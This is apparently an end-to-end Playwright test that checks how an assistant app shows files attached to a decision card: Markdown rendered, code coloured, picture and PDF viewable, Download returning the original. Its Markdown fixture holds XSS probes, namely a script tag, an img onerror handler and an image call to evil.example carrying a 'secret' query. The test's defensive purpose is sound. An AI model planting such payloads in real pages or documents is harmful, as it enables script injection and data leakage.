// End-to-end check that a file on a "Waiting on you" card is read in PPM, never only downloaded:
//   1. A manager's needs_decision report attaches a Markdown draft (~18 KB), a picture, a PDF and a
//      TypeScript file; the card carries all four.
//   2. Telegram is as before: each file follows the card as a document replying to it.
//   3. At 1440 and at 390: every row has its view button (Read / Open / View) beside Download, at
//      the standard heights (28 / 26 px). Read on the Markdown shows it rendered (headings, table,
//      code block) with no script run and nothing fetched from outside PPM; Read on the .ts file
//      shows it coloured; Open shows the picture; View shows the PDF. Download still answers the
//      original bytes as an attachment.
//
// Usage:
//   PPM_ASSISTANT_WEB_DIR=<web build with Monaco staged> PPM_CARD_FILE_READ_SHOTS=<dir> \
//   node tests/e2e/assistant-card-file-read-e2e.mjs
//
// Playwright comes from PPM_PLAYWRIGHT_MODULE (preset in the ppm-e2e-chromium image).
import { execFileSync } from "node:child_process";
import { existsSync, readdirSync, readFileSync, rmSync } from "node:fs";
import { mkdtemp, mkdir, writeFile } from "node:fs/promises";
import { createServer } from "node:net";
import { tmpdir, homedir } from "node:os";
import { join, resolve } from "node:path";
import { pathToFileURL } from "node:url";
import { deflateSync } from "node:zlib";
import assert from "node:assert/strict";
import { fixtureApi, phone, startChild, until } from "./assistant-telegram/harness.mjs";
import { loopKit } from "./assistant-manager-loop/loop-kit.mjs";

const sandbox = await mkdtemp(join(tmpdir(), "ppm-card-file-read-e2e-"));
const shotsDir = resolve(process.env.PPM_CARD_FILE_READ_SHOTS ?? join(sandbox, "shots"));
const logs = join(shotsDir, "logs");
const ppm = join(sandbox, "ppm"), home = join(sandbox, "home"), alpha = join(sandbox, "alpha");
await Promise.all([shotsDir, logs, ppm, home, alpha, join(alpha, "out"), join(alpha, "docs"), join(alpha, "src")].map((p) => mkdir(p, { recursive: true })));
for (const name of readdirSync(shotsDir)) if (name.endsWith(".png")) rmSync(join(shotsDir, name), { force: true });
const webDir = resolve(process.env.PPM_ASSISTANT_WEB_DIR ?? "dist/web");
assert(existsSync(join(webDir, "assets/monaco/vs/loader.js")), `no web build with Monaco at ${webDir}`);
const OWNER = 1001;
const checks = [];
const ok = (name) => { checks.push(name); console.log(`PASS ${name}`); };

/** A plain PNG with a darker band. */
function png(w, h, [r, g, b]) {
  const crcTable = Array.from({ length: 256 }, (_, n) => { let c = n; for (let k = 0; k < 8; k++) c = c & 1 ? 0xedb88320 ^ (c >>> 1) : c >>> 1; return c >>> 0; });
  const crc = (buf) => { let c = 0xffffffff; for (const x of buf) c = crcTable[(c ^ x) & 0xff] ^ (c >>> 8); return (c ^ 0xffffffff) >>> 0; };
  const chunk = (type, data) => {
    const len = Buffer.alloc(4); len.writeUInt32BE(data.length);
    const td = Buffer.concat([Buffer.from(type), data]);
    const c = Buffer.alloc(4); c.writeUInt32BE(crc(td));
    return Buffer.concat([len, td, c]);
  };
  const ihdr = Buffer.alloc(13); ihdr.writeUInt32BE(w, 0); ihdr.writeUInt32BE(h, 4); ihdr[8] = 8; ihdr[9] = 2;
  const rows = [];
  for (let y = 0; y < h; y++) {
    const band = y > h * 0.7;
    const row = Buffer.alloc(1 + w * 3);
    for (let x = 0; x < w; x++) { row[1 + x * 3] = band ? r / 2 : r; row[2 + x * 3] = band ? g / 2 : g; row[3 + x * 3] = band ? b / 2 : b; }
    rows.push(row);
  }
  return Buffer.concat([Buffer.from([137, 80, 78, 71, 13, 10, 26, 10]), chunk("IHDR", ihdr), chunk("IDAT", deflateSync(Buffer.concat(rows))), chunk("IEND", Buffer.alloc(0))]);
}

/** A one-page PDF saying `text`, with a correct cross-reference table. */
function pdf(text) {
  const objs = [
    "<< /Type /Catalog /Pages 2 0 R >>",
    "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
    "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> >>",
    null,
    "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
  ];
  const stream = `BT /F1 24 Tf 72 760 Td (${text}) Tj ET`;
  objs[3] = `<< /Length ${stream.length} >>\nstream\n${stream}\nendstream`;
  let out = "%PDF-1.4\n";
  const offsets = [];
  objs.forEach((o, i) => { offsets.push(out.length); out += `${i + 1} 0 obj\n${o}\nendobj\n`; });
  const xref = out.length;
  out += `xref\n0 ${objs.length + 1}\n0000000000 65535 f \n${offsets.map((o) => `${String(o).padStart(10, "0")} 00000 n \n`).join("")}`;
  out += `trailer\n<< /Size ${objs.length + 1} /Root 1 0 R >>\nstartxref\n${xref}\n%%EOF\n`;
  return Buffer.from(out, "latin1");
}

/** A draft like the one the user could not read: ~18 KB of headings, lists, tables and code. */
function draft() {
  const parts = [
    "# Login as — ticket drafts (07/12)", "",
    "Bản nháp các ticket cho tính năng **Login as**. Mỗi ticket có mô tả, tiêu chí chấp nhận và rủi ro.", "",
    "<script>window.__cardFileRan = 1</script>", "",
    "<img src=x onerror=\"window.__cardFileRan = 2\">", "",
    "![tracking pixel](https://evil.example/pixel.png?k=secret)", "",
  ];
  for (let i = 1; parts.join("\n").length < 18 * 1024; i++) {
    parts.push(
      `## NX-${4100 + i} Login as: bước ${i}`, "",
      "| Trường | Giá trị |", "|---|---|", `| Ưu tiên | ${i % 3 === 0 ? "Cao" : "Trung bình"} |`, `| Ước lượng | ${i} ngày |`, "",
      "**Tiêu chí chấp nhận**", "",
      "- [ ] Quản trị viên chọn một người dùng và đăng nhập thay họ", "- [ ] Mọi thao tác được ghi lại trong nhật ký", "- [x] Phiên hết hạn sau 30 phút", "",
      "```ts", `export function loginAs${i}(adminId: string, userId: string) {`, "  return audit.record({ adminId, userId, at: new Date() });", "}", "```", "",
    );
  }
  return parts.join("\n");
}

async function freePort() {
  const l = createServer();
  await new Promise((r) => l.listen(0, "127.0.0.1", r));
  const p = l.address().port;
  await new Promise((r) => l.close(r));
  return p;
}

const onboardingDone = () => {
  if (window.top !== window) return;
  localStorage.setItem("ppm-onboarding-v1", JSON.stringify({ version: 1, status: "dismissed", familiarity: null, goal: null, currentStep: null, completed: [], skipped: [], projectName: null, sessionId: null }));
};

const MD = "login-as-tickets-draft-261207.md";
await writeFile(join(alpha, "README.md"), "# Alpha\n");
await writeFile(join(alpha, "docs", MD), draft());
await writeFile(join(alpha, "out", "poster.png"), png(900, 1600, [99, 102, 241]));
await writeFile(join(alpha, "docs", "brief.pdf"), pdf("Login as brief"));
await writeFile(join(alpha, "src", "login-as.ts"), [
  "// Login as: the admin acts as a user, audited.",
  "export interface LoginAs { adminId: string; userId: string; until: Date }",
  "",
  "export function startLoginAs(adminId: string, userId: string): LoginAs {",
  "  const until = new Date(Date.now() + 30 * 60_000);",
  "  return { adminId, userId, until };",
  "}",
  "",
].join("\n"));
{
  const git = (...args) => execFileSync("git", args, { cwd: alpha, stdio: "pipe" });
  git("init", "-q");
  git("-c", "user.email=e2e@example.invalid", "-c", "user.name=e2e", "add", "README.md");
  git("-c", "user.email=e2e@example.invalid", "-c", "user.name=e2e", "commit", "-q", "-m", "init");
}

let fake, backend, browser;
let failure = null;
try {
  const f = startChild("bun", ["tests/e2e/fixtures/fake-telegram-server.ts"], { env: { ...process.env }, log: join(logs, "fake-telegram.log"), ready: /FAKE_TELEGRAM (\{.*\})/ });
  fake = f.child;
  const fakeInfo = JSON.parse((await f.ready)[1]);
  const port = await freePort();
  const web = `http://127.0.0.1:${port}`;
  const env = {
    ...process.env, PPM_HOME: ppm, HOME: home, USERPROFILE: home, PPM_HTML_TEST_REAL_HOME: homedir(),
    PPM_HTML_TEST_PORT: String(port), PPM_ASSISTANT_WEB_DIR: webDir,
    PPM_ASSISTANT_FIXTURE_STATE: join(sandbox, "scripted-provider-state.json"),
    PPM_ASSISTANT_APPROVAL_TIMEOUT_MS: "180000",
    PPM_ASSISTANT_MANAGER_LOOP: "1",
    PPM_ASSISTANT_FAKE_TELEGRAM: "1", PPM_TELEGRAM_API_BASE: fakeInfo.api, PPM_ASSISTANT_FAKE_TELEGRAM_TOKEN: fakeInfo.token,
    PPM_ASSISTANT_FAKE_TELEGRAM_CHATS: JSON.stringify([[String(OWNER), String(OWNER), "Phone"]]),
    PPM_ASSISTANT_FAKE_TELEGRAM_DEBOUNCE_MS: "200", PPM_ASSISTANT_FIXTURE_TG_DELAY_SCALE: "0.05",
  };
  delete env.PPM_ALLOW_PROD_DB;
  delete env.PPM_ASSISTANT_FIXTURE_RESUME;
  const b = startChild("bun", ["tests/e2e/fixtures/assistant-server.ts"], { env, log: join(logs, "fixture.log"), ready: /Assistant fixture ready/ });
  backend = b.child;
  await b.ready;
  console.log(`fixture server pid=${backend.pid} port=${port}; fake telegram pid=${fake.pid}`);
  const fx = fixtureApi(web);
  const tg = phone(fakeInfo.control);
  await fx.post("/api/projects", { name: "alpha", path: alpha });
  await until("bridge running", async () => (await fx.tg("bridge")).running, 30000);
  const main = (await fx.post("/api/project/__assistant__/chat/sessions", { providerId: "claude", title: "Assistant" })).data.id;
  await fx.post("/api/assistant/telegram/bind", { sessionId: main, chatId: String(OWNER) });
  const settings = async () => (await fx.api("/api/assistant/settings")).data.settings;
  await fx.api("/api/assistant/settings", { method: "PUT", body: JSON.stringify({ ...(await settings()), timezone: "UTC", digest: { enabled: false, time: "08:00" } }) });
  const aChat = (await fx.post("/api/project/alpha/chat/sessions", { providerId: "claude", title: "Alpha lead" })).data.id;
  await fx.api("/api/assistant/managers/alpha", { method: "PUT", body: JSON.stringify({ sessionId: aChat }) });

  const modulePath = process.env.PPM_PLAYWRIGHT_MODULE;
  const pw = modulePath ? await import(pathToFileURL(modulePath).href) : await import("playwright");
  browser = await pw.chromium.launch({
    headless: true, args: ["--disable-dev-shm-usage"],
    ...(process.env.PPM_PLAYWRIGHT_EXECUTABLE ? { executablePath: process.env.PPM_PLAYWRIGHT_EXECUTABLE } : {}),
    ...(process.env.PPM_PLAYWRIGHT_CHANNEL ? { channel: process.env.PPM_PLAYWRIGHT_CHANNEL } : {}),
  });
  const desk = await browser.newContext({ viewport: { width: 1440, height: 900 }, serviceWorkers: "block" });
  await desk.addInitScript(onboardingDone);
  const page = await desk.newPage();
  const k = loopKit({ web, fx, tg, page, shotsDir, owner: OWNER, record: (id, name) => ok(`setup ${id}: ${name}`) });

  // 1. The report puts four files on a "Waiting on you" card.
  const TITLE = "Login as: approve the ticket drafts?";
  const files = [`docs/${MD}`, "out/poster.png", "docs/brief.pdf", "src/login-as.ts"];
  await k.managerTurn("alpha", aChat, "f-read", [{ session: "report_to_assistant", args: {
    kind: "needs_decision", title: TITLE, body: "The drafts are attached. Approve to file them in Jira.", files,
  } }], `Report: ${TITLE}`);
  const [filed] = await k.answered("f-read", 1);
  assert.equal(filed.isError, false, filed.text);
  await k.idle(aChat);
  const card = await k.cardOf("needs_decision", "Login as");
  assert.deepEqual(card.payload.files.map((x) => [x.name, x.kind]), [[MD, "other"], ["poster.png", "image"], ["brief.pdf", "pdf"], ["login-as.ts", "other"]]);
  ok("a needs_decision card carries the Markdown draft, a picture, a PDF and a .ts file");

  // 2. Telegram as before: each file as a document replying to the card.
  const cardMsg = await tg.waitFor(OWNER, "the card", (m) => m.text.includes("Login as") && m.text.includes("4 files"), 30000);
  const docs = await until("the four files as documents", async () => {
    const d = (await tg.sent(OWNER)).filter((m) => m.file?.method === "sendDocument" && m.reply_to === cardMsg.message_id);
    return d.length >= 4 ? d : null;
  }, 60000);
  assert.deepEqual(docs.map((d) => d.file.filename).sort(), [MD, "brief.pdf", "login-as.ts", "poster.png"].sort());
  ok("Telegram: the four files follow the card as documents, unchanged");

  // Nothing may be fetched from outside PPM while a card file is read.
  const outside = [];
  const watch = (pg) => pg.on("request", (r) => { if (!r.url().startsWith(web) && /^https?:/.test(r.url())) outside.push(r.url()); });
  watch(page);

  const heights = (loc) => loc.evaluate((el) => [...el.querySelectorAll("[data-card-file-open], [data-card-file-download]")]
    .map((b) => Math.round(b.getBoundingClientRect().height)).filter((h) => h > 0));
  const row = (rows, name) => rows.locator("[data-card-file]").filter({ hasText: name }).first();

  /** Reads each file on the card in `pg` and screenshots it; `tag` is 1440 or 390. */
  async function readAll(pg, tag, px, tap) {
    const press = (loc) => (tap ? loc.tap() : loc.click());
    await pg.goto(`${web}/project/alpha/assistant`);
    const rows = pg.locator("[data-card-files]:visible").first();
    await rows.waitFor({ timeout: 30000 });
    await rows.scrollIntoViewIfNeeded();
    const labels = await rows.locator("[data-card-file]").evaluateAll((els) => els.map((el) => ({
      open: el.querySelector("[data-card-file-open]")?.textContent ?? null,
      download: Boolean(el.querySelector("[data-card-file-download]")),
    })));
    assert.deepEqual(labels, [
      { open: "Read", download: true }, { open: "Open", download: true }, { open: "View", download: true }, { open: "Read", download: true },
    ], `${tag}: every file has its view button beside Download`);
    const hs = await heights(rows);
    assert.ok(hs.length === 8 && hs.every((h) => h === px), `${tag}: buttons are ${px}px (${hs})`);
    await pg.waitForTimeout(400);
    await rows.screenshot({ path: join(shotsDir, `${tag}-card-files.png`) });
    await pg.screenshot({ path: join(shotsDir, `${tag}-assistant-with-card.png`) });

    // Markdown, rendered.
    await press(row(rows, MD).locator("[data-card-file-open]"));
    const article = pg.locator("[data-card-file-viewer=markdown] [data-card-file-text=markdown]");
    await article.waitFor({ timeout: 30000 });
    assert.equal(await article.locator("h1").first().textContent(), "Login as — ticket drafts (07/12)");
    assert.ok(await article.locator("h2").count() >= 5, `${tag}: the draft's sections are headings`);
    assert.ok(await article.locator("table").count() >= 5, `${tag}: its tables are tables`);
    assert.ok(await article.locator("pre").count() >= 5, `${tag}: its code blocks are code blocks`);
    assert.equal(await article.locator("script, img").count(), 0, `${tag}: no script element and no image loaded on its own`);
    assert.equal(await pg.evaluate(() => window.__cardFileRan), undefined, `${tag}: nothing in the file ran`);
    const scrolls = await pg.locator("[data-card-file-viewer] > header + div").evaluate((el) => el.scrollHeight > el.clientHeight * 3);
    assert.ok(scrolls, `${tag}: the whole draft is there to scroll through`);
    assert.ok(await pg.locator("[data-card-file-viewer] [data-card-file-download]").isVisible(), `${tag}: Download stays in the viewer`);
    await pg.waitForTimeout(500);
    await pg.screenshot({ path: join(shotsDir, `${tag}-read-markdown.png`) });
    await press(pg.locator("[data-card-file-close]"));

    // Code, coloured.
    await press(row(rows, "login-as.ts").locator("[data-card-file-open]"));
    const code = pg.locator("[data-card-file-viewer=code] [data-card-file-text=code]");
    await code.waitFor({ timeout: 30000 });
    await until(`${tag}: the .ts file is coloured`, async () => (await code.locator(".shiki-block span[style*=color]").count()) > 3, 30000, 200);
    assert.match(await code.textContent(), /export function startLoginAs/);
    await pg.waitForTimeout(300);
    await pg.screenshot({ path: join(shotsDir, `${tag}-read-code.png`) });
    await press(pg.locator("[data-card-file-close]"));

    // Picture.
    await press(row(rows, "poster.png").locator("[data-card-file-open]"));
    await pg.locator("[data-card-file-viewer=image] img").waitFor({ timeout: 15000 });
    await pg.waitForTimeout(300);
    await pg.screenshot({ path: join(shotsDir, `${tag}-view-picture.png`) });
    await press(pg.locator("[data-card-file-close]"));

    // PDF.
    await press(row(rows, "brief.pdf").locator("[data-card-file-open]"));
    const frame = pg.locator("[data-card-file-viewer=pdf] iframe");
    await frame.waitFor({ timeout: 15000 });
    assert.match(await frame.getAttribute("src"), /^blob:/, `${tag}: the PDF is drawn from a blob of its bytes`);
    await pg.waitForTimeout(1200);
    await pg.screenshot({ path: join(shotsDir, `${tag}-view-pdf.png`) });
    await press(pg.locator("[data-card-file-close]"));

    // Download still answers the original, as an attachment.
    const href = await row(rows, MD).locator("[data-card-file-download]").getAttribute("href");
    const res = await pg.evaluate(async (u) => {
      const r = await fetch(u);
      return { status: r.status, disposition: r.headers.get("content-disposition"), type: r.headers.get("content-type"), text: await r.text() };
    }, href);
    assert.equal(res.status, 200);
    assert.match(res.disposition, /^attachment;/);
    assert.equal(res.type, "application/octet-stream");
    assert.equal(res.text, readFileSync(join(alpha, "docs", MD), "utf8"));
  }

  await readAll(page, "1440", 28, false);
  ok("1440: Read shows the draft rendered (headings, tables, code; no script, no image loaded), Read shows the .ts coloured, Open the picture, View the PDF; buttons 28 px; Download gives the original as an attachment");

  const phoneCtx = await browser.newContext({ viewport: { width: 390, height: 844 }, deviceScaleFactor: 2, isMobile: true, hasTouch: true, serviceWorkers: "block" });
  await phoneCtx.addInitScript(onboardingDone);
  const mob = await phoneCtx.newPage();
  watch(mob);
  await mob.goto(`${web}/`);
  await mob.evaluate((t) => localStorage.setItem("ppm-auth-token", t), await page.evaluate(() => localStorage.getItem("ppm-auth-token") ?? ""));
  await readAll(mob, "390", 26, true);
  ok("390: the same, with buttons 26 px");

  assert.deepEqual(outside, [], "nothing was fetched from outside PPM");
  ok("no request left PPM while the files were read");
} catch (e) {
  failure = e;
  console.error(`FAIL ${e?.stack ?? e}`);
  for (const [i, ctx] of (browser?.contexts() ?? []).entries()) await ctx.pages()[0]?.screenshot({ path: join(shotsDir, `failure-${i}.png`) }).catch(() => {});
} finally {
  await browser?.close().catch(() => {});
  for (const child of [backend, fake]) {
    if (!child?.pid) continue;
    try { process.kill(child.pid); console.log(`stopped pid ${child.pid}`); } catch { /* already gone */ }
  }
  console.log(`\n${checks.length} checks passed; shots in ${shotsDir}; logs in ${logs}`);
}
if (failure) process.exit(1);
